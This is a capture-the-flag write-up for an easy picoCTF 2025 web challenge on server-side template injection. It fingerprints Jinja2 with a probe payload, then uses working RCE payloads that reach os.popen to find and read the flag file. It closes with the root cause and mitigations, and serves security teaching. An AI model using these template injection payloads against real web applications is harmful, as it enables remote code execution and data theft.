# picoCTF 2025 — SSTI1

- **Platform:** CyLab Security Academy (picoCTF 2025)
- **Category:** Web Exploitation
- **Difficulty:** Easy
- **Tools Used:** Web Browser

## 1. Challenge Overview

> *"I made a cool website where you can announce whatever you want! Try it out! I heard templating is a cool and modular way to build web apps!"*

We are given a web application that displays user-submitted announcements. Both the title (`SSTI1`) and the description hint at **Server-Side Template Injection (SSTI)**.

## 2. Detecting the Template Engine

To confirm SSTI and fingerprint the backend template engine, we submit the classic probe payload into the announcement input:

```jinja2
{{7*'7'}}
```

The page renders:

```text
7777777
```

This confirms two things:
1. User input is being evaluated directly inside a server-side template (SSTI confirmed).
2. The template engine is **Jinja2 (Python)** — in Python, multiplying an integer by a string (`7 * '7'`) repeats the string, producing `7777777` (whereas engines like Twig return `49`).

## 3. Exploitation (Remote Code Execution)

Now that we know the backend runs Python/Jinja2, we can traverse Python's object attributes (`self.__init__.__globals__.__builtins__`) to access `__import__('os')` and execute system commands via `popen()`.

First, we search the filesystem for the flag file:

```jinja2
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('find / -name flag 2>/dev/null').read() }}
```

This returns the flag path:

```text
/challenge/flag
```

Next, we modify the command to read the file:

```jinja2
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('cat /challenge/flag').read() }}
```

Submitting this payload prints the flag:

```text
academy{*******************}
```

## 4. Key Takeaways & Mitigations

- **Root Cause:** Passing raw user input directly into a template string (e.g., `render_template_string(user_input)` in Flask/Jinja2) allows attackers to inject template expressions and achieve **Remote Code Execution (RCE)**.
- **Mitigations:**
  - Never concatenate or embed untrusted user input directly into template source code.
  - Always pass user input strictly as **template context variables** (e.g., `render_template("index.html", message=user_input)`), where Jinja2 treats it as data and auto-escapes it instead of executing it.
  - Run web applications with least privilege and consider sandboxed/logic-less template engines when dynamic user templates are strictly required.
